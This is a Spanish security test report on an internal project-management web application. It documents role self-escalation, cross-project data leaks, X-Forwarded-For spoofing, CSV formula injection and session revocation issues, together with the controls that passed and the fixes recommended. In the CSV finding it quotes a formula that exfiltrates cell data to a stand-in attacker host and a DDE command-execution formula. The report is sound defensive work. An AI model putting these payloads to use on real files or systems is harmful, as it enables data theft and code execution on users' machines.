# Informe de seguridad

Fecha: 2026-12-02 · Casos: D01–D13, E01–E14, S01–S14, X02, UI-XSS, UI-SESION, AD03, AD09, AD12, AD13 · Evidencia: `evidencias/resultados-funcional.json`, `resultados-tecnica.json`, `resultados-adversarial.json`

Todas las pruebas usaron cuentas ficticias en un entorno aislado. No se probaron sistemas de terceros.

## 1. Resumen

| Severidad | Defectos |
|---|---|
| CRÍTICO | DEF-001 escalada de privilegios dentro del proyecto |
| ALTO | DEF-002 fuga de información entre proyectos · DEF-007 falsificación de IP a través del frontend |
| MEDIO | DEF-009 inyección de fórmulas en CSV · DEF-015 revocación de sesión con dos pestañas |
| BAJO | DEF-022 Swagger público · DEF-023 enumeración de cuentas · DEF-029 fórmulas aceptadas en la importación |
| Observaciones | OBS-01 cookies sin `Secure` (entorno HTTP) · OBS-02 sin CSP/HSTS · OBS-05 IP compartida detrás del proxy/Docker |

## 2. Hallazgos

### DEF-001 — CRÍTICO — Escalada de privilegios por auto-asignación de rol (D11)
- **Pasos:** usuario con rol COORDINADOR en un proyecto (tiene `core.proyecto.asignar_miembros`). POST de asignación de sí mismo con rol GERENCIA en ese proyecto → **201**. Luego anula una planilla aprobada → **201**.
- **Controles que sí funcionaron:** no puede asignarse roles globales (403), no puede editar permisos (403), no puede asignar ADMIN en el proyecto (422).
- **Causa:** el permiso de asignar miembros no limita qué roles se pueden otorgar.
- **Recomendación:** prohibir la auto-asignación y exigir que los permisos del rol otorgado sean un subconjunto de los permisos efectivos del actor.

### DEF-002 — ALTO — Fuga de información entre proyectos (D13)
Un usuario con rol en **un solo** proyecto obtiene con permisos de lectura que cualquier rol de proyecto concede:
- `/ventas`: procesos, montos referenciales y proyectos vinculados de **3** proyectos ajenos.
- `/empresas/:id`: los proyectos de la empresa, incluidos **3** ajenos.
- `/componentes/:id/trazabilidad`: proyecto, empresa, planilla, costos y distribuidor de cada uso (**1** proyecto ajeno).
- `/usuarios/opciones`: el correo de **todos** los usuarios (7).

El acceso **directo** a recursos ajenos por ID está bien protegido (403; AD09 barrió los IDs 1..60 de planillas, ítems y exportaciones: 0 accesibles). La fuga es por **listados y agregados**.

### DEF-007 — ALTO — Falsificación de X-Forwarded-For a través del frontend (AD13)
- La API confía en `X-Forwarded-For` cuando la conexión viene de loopback (el servidor Next). Next reenvía la cabecera que envía el cliente.
- **Control** (cliente externo 192.0.2.2 → Next → API, sin falsificar): 10 × 401 y luego **429** (el límite funciona), pero la IP registrada es **127.0.0.1** para todos los usuarios.
- **Falsificado** (misma prueba con X-Forwarded-For aleatorio): **14 × 401 sin ningún 429**; la auditoría registra la IP inventada **203.0.113.14**.
- **Consecuencias:** fuerza bruta sin límite por IP (queda el bloqueo por cuenta tras 5 intentos); registros de auditoría con IP falsa; y, sin falsificar, todos los usuarios comparten un mismo cupo de 600 solicitudes/min (OBS-05), lo que también ocurre en Docker.
- **Recomendación:** que el proxy sobrescriba (no agregue) X-Forwarded-For con la IP real, y que la API confíe solo en el salto conocido.

### DEF-009 — MEDIO — Inyección de fórmulas en CSV (S10) y DEF-029 — BAJO — en la importación (AD10)
Una descripción `=HYPERLINK("http://atacante.test/?d="&A1,"Ver")` se exporta tal cual; la importación acepta `=cmd|' /C calc'!A0`. Al abrir el archivo en Excel se interpretan como fórmulas. Recomendación: anteponer `'` a celdas que empiezan con `= + - @` (tabulación o retorno de carro) en exportación e importación.

### DEF-015 — MEDIO — Dos pestañas revocan la sesión (AD12)
El refresh token rota y su reutilización se trata como robo. Dos renovaciones casi simultáneas: la siguiente renovación responde 401 y la sesión queda revocada con motivo `REUTILIZACION_REFRESH`. Para el usuario: cierre de sesión inesperado al trabajar con varias pestañas. Recomendación: período de gracia de pocos segundos para el token anterior, o coordinar la renovación entre pestañas.

### DEF-022 — BAJO — Swagger público en producción (S06)
`GET /api/docs` → 200 sin autenticación con `NODE_ENV=production`. Expone el mapa de la API (no datos).

### DEF-023 — BAJO — Enumeración de cuentas (S11)
Tras 5 fallos, un correo existente responde `CUENTA_BLOQUEADA` y uno inexistente sigue con `CREDENCIALES_INVALIDAS`.

## 3. Controles verificados como correctos

| Control | Casos | Resultado |
|---|---|---|
| Contraseñas Argon2id, política de complejidad, cambio obligatorio inicial | E01–E04, S12 | correcto (débil → 400; repetida → 422) |
| MFA TOTP obligatorio; códigos de un solo uso; anti-replay; códigos de recuperación de un uso | E05–E12 | correcto (el anti-replay incluso afectó al arnés: ver informe principal §10) |
| Bloqueo por intentos fallidos por cuenta | E10 | correcto |
| Sesiones: cookies HttpOnly, SameSite=Strict, access 15 min, refresh 8 h acotado a `/api/auth` | S04 | correcto (`Secure` desactivado solo por HTTP local: OBS-01) |
| Revocación inmediata: cambio de rol, quitar permiso, desactivar usuario durante la sesión | AD03, UI-SESION | 403/401 inmediatos; la UI redirige al login |
| CSRF: cabecera obligatoria y Origin ajeno | S03 | 403 |
| Inyección SQL en búsqueda, filtros y orden | S01 | sin efecto (consultas parametrizadas; orden con lista blanca) |
| XSS almacenado | S02, UI-XSS | contenido escapado; 0 scripts ejecutados |
| Mass assignment | S07 | campos no permitidos ignorados |
| IDOR por ID directo (lectura y escritura) | S08, AD09 | 403 en todos los casos |
| Errores sin detalles internos (sin trazas ni SQL) | S09 | correcto |
| Respuestas sin hashes, secretos ni tokens | S14 | 9 rutas, 0 hallazgos |
| Arranque rechazado con secretos débiles | S13 | la API no inicia |
| Secretos fuera del repositorio | X02 | 192 archivos versionados, 0 secretos; `.env` ignorados |
| Cabeceras | S05 | `nosniff`, `X-Frame-Options: DENY`, sin `X-Powered-By`; **faltan CSP y HSTS (OBS-02)** |

## 4. Recomendaciones previas a producción

1. Corregir DEF-001, DEF-002 y DEF-007 (bloqueantes).
2. Desplegar con HTTPS, `COOKIE_SECURE=true`, HSTS y una CSP básica.
3. Deshabilitar Swagger en producción.
4. En Docker, configurar el proxy para propagar la IP real del cliente (ver OBS-05).
5. Unificar los mensajes de autenticación (DEF-023) y neutralizar fórmulas en archivos (DEF-009/029).
